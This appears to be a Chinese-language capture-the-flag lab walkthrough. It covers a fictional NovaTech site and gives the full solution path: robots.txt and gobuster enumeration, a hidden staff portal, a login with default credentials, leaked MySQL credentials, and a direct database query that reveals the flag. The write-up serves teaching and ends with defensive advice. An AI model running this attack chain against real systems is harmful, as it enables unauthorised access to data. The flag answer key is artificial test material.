# NovaTech Solutions：发现隐藏登录入口

## 场景概述

学员需要评估一家公司的 Web 网站。主站看似简单的宣传页面，但目录枚举会揭示使用默认凭据的隐藏员工门户。门户仪表盘泄露数据库连接信息，可直接访问后端 MySQL 服务器。Flag 的各个片段散落在这些入口中。

本靶场强调使用 **gobuster/dirb** 进行信息收集；没有目录枚举，就无法推进后续步骤。

## 架构

```
┌─────────────┐                    ┌─────────────┐
│    学员      │ ──── HTTP:80 ───▶ │   webapp     │
│ (Kali 虚拟机)│                   │ (Flask 应用) │
│              │                   └──────┬───────┘
│              │                          │ 泄露数据库凭据
│              │                          ▼
│              │ ── MySQL:3306 ──▶ ┌─────────────┐
│              │   (直接访问)      │  dbserver    │
└─────────────┘                    │ (MySQL 8.0)  │
                                   └──────────────┘
```

**Flag 片段：**
- 片段 1（`h1dd3n`）：隐藏员工门户登录页中的 HTML 注释。
- 片段 2（`d3f4ult`）：登录后显示在员工仪表盘上。
- 片段 3（`3xp0s3d`）：存放于 MySQL 的 `audit_tokens` 表中。

## 解题步骤

### 第 1 步：初步侦察

访问网站：
```bash
curl http://<webapp_ip>/
```

检查 robots.txt：
```bash
curl http://<webapp_ip>/robots.txt
```

输出暴露了隐藏路径：
```
Disallow: /staff-portal/
Disallow: /backup/
Disallow: /api/
Disallow: /internal/
```

### 第 2 步：用 Gobuster 枚举目录

```bash
gobuster dir -u http://<webapp_ip> -w /usr/share/wordlists/dirb/common.txt
```

可以找到 `/staff-portal/`、`/backup/`、`/api/`、`/about`、`/contact`、`/services` 等路径。

### 第 3 步：调查员工门户

```bash
curl -s http://<webapp_ip>/staff-portal/ | grep '<!--'
```

HTML 注释显示：
```html
<!-- NovaTech Staff Portal v2.1 | Build: h1dd3n-a7f2 | Deployed: 2024-09-15 staging-3 -->
```

**令牌 1：** `h1dd3n`

### 第 4 步：使用默认凭据登录

```bash
curl -s -c cookies.txt -X POST http://<webapp_ip>/staff-portal/login \
    -d 'username=admin&password=NovaTech2024#' -L
```

仪表盘显示系统状态，其中包括：

| 组件 | 值 |
|-----------|-------|
| 认证令牌前缀 | `d3f4ult` |

**令牌 2：** `d3f4ult`

### 第 5 步：提取数据库凭据

仪表盘的“应用配置”面板显示：
```
DB_HOST=novatech-db
DB_PORT=3306
DB_NAME=novatech
DB_USER=novatech_app
DB_PASS=Pr0d_DB_2024#
```

### 第 6 步：连接 MySQL

```bash
mysql -h <dbserver_ip> -u novatech_app -p'Pr0d_DB_2024#' novatech \
    -e "SELECT * FROM audit_tokens"
```

输出：
```
+----+---------------------+------------------+...+
| id | token_name          | token_value      |...|
+----+---------------------+------------------+...+
|  1 | db_health_check     | healthy_2024Q3   |...|
|  2 | backup_verification | bkp_verified_0914|...|
|  3 | assessment_marker   | 3xp0s3d          |...|
|  4 | schema_version      | v3.2.1_prod      |...|
+----+---------------------+------------------+...+
```

**令牌 3：** `3xp0s3d`

### 第 7 步：组合 Flag

```
OCR{h1dd3n_d3f4ult_3xp0s3d}
```

## 常见错误

- **跳过目录枚举。** 公开页面没有员工门户的链接；必须使用 gobuster/dirb 找到它。
- **不检查 robots.txt。** 这是指向隐藏路径的第一条线索。
- **不查看 HTML 源码。** 令牌 1 藏在 HTML 注释中，页面渲染后不可见。
- **猜测复杂密码。** 默认凭据使用简单模式：`admin` 加上与公司名称和年份有关的密码。
- **忽略配置面板。** 仪表盘泄露的数据库凭据是访问数据库服务器的关键。
- **使用 root 连接 MySQL。** 应使用应用凭据（`novatech_app`）。

## 技术细节

- **Web 服务器：** Python Flask，监听 80 端口。
- **数据库：** MySQL 8.0，使用应用级用户权限。
- **隐藏门户：** `/staff-portal/`，通过 Cookie 管理会话。
- **漏洞链：** 信息泄露 → 默认凭据 → 凭据泄露 → 数据库访问。

## 防御建议

- 生产部署前移除管理接口，或严格限制其访问。
- 禁用默认凭据，并要求用户首次登录时修改密码。
- 删除包含构建信息、版本号和内部引用的 HTML 注释。
- 不要在网页中展示数据库凭据；使用有访问控制的环境变量管理凭据。
- 对数据库服务器实施适当的访问控制，例如 IP 允许列表或仅通过 VPN 访问。
- robots.txt 用于搜索引擎管理，不能充当安全控制；其中的路径会暴露给访问者。
